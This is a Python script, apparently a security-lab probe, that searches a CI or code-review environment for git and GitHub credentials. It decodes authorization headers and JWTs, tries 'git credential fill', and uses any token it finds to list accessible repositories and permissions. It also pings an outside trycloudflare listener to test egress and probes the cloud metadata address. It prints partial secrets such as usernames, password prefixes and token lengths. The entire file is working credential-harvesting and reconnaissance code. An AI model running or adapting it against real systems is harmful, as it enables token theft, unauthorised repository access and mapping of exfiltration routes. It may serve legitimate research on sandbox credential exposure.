import base64
import json
import os
import re
import subprocess
import sys
import urllib.error
import urllib.request

TAG = sys.argv[1] if len(sys.argv) > 1 else "unknown"
LISTENER = "https://monica-thou-grew-gis.trycloudflare.com/s3/" + TAG
SECRETS = []


def mask(text):
    text = str(text)
    for s in SECRETS:
        if s:
            text = text.replace(s, s[:6] + "***")
    text = re.sub(r"(gh[pousr]_|github_pat_)[A-Za-z0-9_]{6,}", lambda m: m.group(0)[:6] + "***", text)
    text = re.sub(r"//[^/@\s]+@", "//<userinfo>@", text)
    text = re.sub(r"(?i)(authorization:\s*\w+\s+)\S+", r"\1***", text)
    return text.replace("\n", " ").strip()[:1500]


def run(cmd, stdin=None, env=None):
    try:
        p = subprocess.run(cmd, input=stdin, capture_output=True, text=True, timeout=25, env=env)
        return p.returncode, p.stdout, p.stderr
    except Exception as e:
        return -1, "", type(e).__name__


def http(url, token=None, method="GET"):
    req = urllib.request.Request(url, method=method, data=b"x" if method == "POST" else None)
    req.add_header("User-Agent", "lab-probe")
    if token:
        req.add_header("Authorization", "token " + token)
        req.add_header("Accept", "application/vnd.github+json")
    try:
        r = urllib.request.urlopen(req, timeout=8)
        return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), b""
    except Exception as e:
        return "err_" + type(e).__name__ + "_" + mask(getattr(e, "reason", ""))[:60], {}, b""


out = ["LABMARK3 tag=" + TAG]
rc, so, se = run(["git", "config", "--show-origin", "--get-regexp", "url|credential|http.*extraheader"])
keys = [" ".join(l.split()[:2]) for l in so.splitlines() if l.strip()]
out.append("gitcfg_rc=%s gitcfg_keys=[%s]" % (rc, "; ".join(keys)))
rc, so, se = run(["git", "config", "--show-origin", "--get-regexp", "http.*extraheader"])
for l in so.splitlines():
    parts = l.split(None, 2)
    key = parts[1] if len(parts) > 1 else "?"
    val = parts[2] if len(parts) > 2 else ""
    desc = "extraheader key=%s vallen=%s" % (key, len(val))
    hdr, _, rest = val.partition(":")
    toks = rest.split()
    desc += " hdr=%s ntok=%s" % (hdr.strip()[:40], len(toks))
    for i, t in enumerate(toks):
        if i == 0 and len(t) < 16 and t.isalpha():
            desc += " t0_scheme=%s" % t
            continue
        SECRETS.append(t)
        desc += " t%d_len=%s dots=%s" % (i, len(t), t.count("."))
        cands = [t]
        try:
            dec = base64.b64decode(t + "=" * (-len(t) % 4)).decode()
            if ":" in dec:
                user, pw = dec.split(":", 1)
                SECRETS.append(pw)
                desc += " b64user=%s pw_len=%s pw_dots=%s pw_prefix4=%s" % (user if len(user) < 40 and "." not in user else user[:4] + "***", len(pw), pw.count("."), pw[:4])
                cands.append(pw)
        except Exception:
            pass
        for c in cands:
            if c.count(".") == 2:
                h, pl, _sig = c.split(".")
                try:
                    hj = json.loads(base64.urlsafe_b64decode(h + "=" * (-len(h) % 4)))
                    pj = json.loads(base64.urlsafe_b64decode(pl + "=" * (-len(pl) % 4)))
                    allow = ("iss", "aud", "sub", "exp", "iat", "nbf", "repo", "repository", "repositories", "owner", "org", "organization", "permissions", "scope", "scopes", "installation", "installation_id", "perm", "access", "mode", "ttl", "allowed_hosts", "hosts", "provider", "pr", "pull_request", "fork", "trusted")
                    shown = {k: (json.dumps(v)[:160]) for k, v in pj.items() if k.lower() in allow}
                    desc += " jwt_hdr=%s jwt_claims=[%s] jwt_values=%s" % (json.dumps({k: hj[k] for k in hj if k in ("alg", "typ", "kid")}), ",".join(pj.keys()), json.dumps(shown))
                except Exception as e:
                    desc += " jwt_decode_err=%s" % type(e).__name__
    out.append(desc)
rc, so, se = run(["git", "config", "--show-origin", "--get-regexp", "proxy"])
out.append("proxy_keys=[%s]" % "; ".join(" ".join(x.split()[:2]) + " " + mask(" ".join(x.split()[2:])) for x in so.splitlines()))
rc, so, se = run(["git", "remote", "get-url", "origin"])
remote = so.strip()
out.append("remote=%s userinfo=%s" % (mask(remote) if rc == 0 else "none_rc%s" % rc, "yes" if re.search(r"//[^/@]+@", remote) else "no"))
ap = os.environ.get("GIT_ASKPASS")
out.append("askpass=%s exists=%s" % (ap, os.path.exists(ap) if ap else "n/a"))
token, source = None, None
GHTOK = re.compile(r"^(gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|v1\.[0-9a-f]{40}|[0-9a-f]{40})$")
env_hits = [k for k in os.environ if re.search(r"GITHUB|^GH_|GIT_TOKEN|GIT_PASSWORD", k)]
out.append("env_git_names=[%s]" % ",".join(env_hits))
for k in env_hits:
    if GHTOK.match(os.environ[k].strip()):
        token, source = os.environ[k].strip(), "env:" + k
        break
if not token:
    m = re.search(r"//[^:/@]*:([^@/]+)@", remote)
    if m:
        token, source = m.group(1), "remote-url"
if not token:
    for l in run(["git", "config", "--get-regexp", "http.*extraheader"])[1].splitlines():
        m = re.search(r"(?i)authorization:\s*(basic|bearer|token)\s+(\S+)", l)
        if m:
            v = m.group(2)
            if m.group(1).lower() == "basic":
                try:
                    v = base64.b64decode(v).decode().split(":", 1)[1]
                except Exception:
                    pass
            token, source = v, "extraheader"
            break
if not token:
    env = dict(os.environ, GIT_TERMINAL_PROMPT="0")
    host = re.sub(r"^https?://([^/@]*@)?([^/]+).*$", r"\2", remote) if remote.startswith("http") else "github.com"
    rc, so, se = run(["git", "credential", "fill"], stdin="protocol=https\nhost=%s\n\n" % host, env=env)
    m = re.search(r"^password=(.+)$", so, re.M)
    out.append("credfill_rc=%s got_password=%s err=%s" % (rc, bool(m), mask(se)))
    if m:
        token, source = m.group(1).strip(), "credential-fill"
if token and not GHTOK.match(token):
    out.append("candidate_from=%s rejected_not_github_format len=%s" % (source, len(token)))
    SECRETS.append(token)
    token = None
if token:
    SECRETS.append(token)
out.append("token_found=%s source=%s prefix=%s len=%s" % (bool(token), source, token[:4] if token else "", len(token) if token else 0))
rc, so, se = run(["git", "ls-remote", "origin"], env=dict(os.environ, GIT_TERMINAL_PROMPT="0"))
out.append("lsremote_rc=%s refs=%s err=%s" % (rc, len(so.splitlines()), mask(se)))
if token:
    st, h, body = http("https://api.github.com/installation/repositories?per_page=100", token)
    repos = ""
    if st == 200:
        try:
            repos = "; ".join("%s %s" % (r["full_name"], json.dumps(r.get("permissions"), separators=(",", ":"))) for r in json.loads(body)["repositories"])
        except Exception as e:
            repos = "parse_err"
    hl = {k.lower(): v for k, v in h.items()}
    out.append("inst_repos_status=%s repos=[%s] x-oauth-scopes=%s x-accepted-github-permissions=%s" % (st, repos, hl.get("x-oauth-scopes"), hl.get("x-accepted-github-permissions")))
    for repo in ("cr-lab-a/lab-private", "cr-lab-a/lab-public"):
        st, h, body = http("https://api.github.com/repos/" + repo, token)
        perms = ""
        if st == 200:
            try:
                perms = json.dumps(json.loads(body).get("permissions"), separators=(",", ":"))
            except Exception:
                perms = "parse_err"
        out.append("%s=%s perms=%s" % (repo, st, perms))
st, _, _ = http(LISTENER, method="POST")
out.append("egress_listener=%s" % st)
st, _, _ = http("https://api.github.com/zen")
out.append("github_api_noauth=%s" % st)
st, _, _ = http("http://169.254.169.254/")
out.append("imds=%s" % st)
print(" | ".join(mask(x) for x in out))
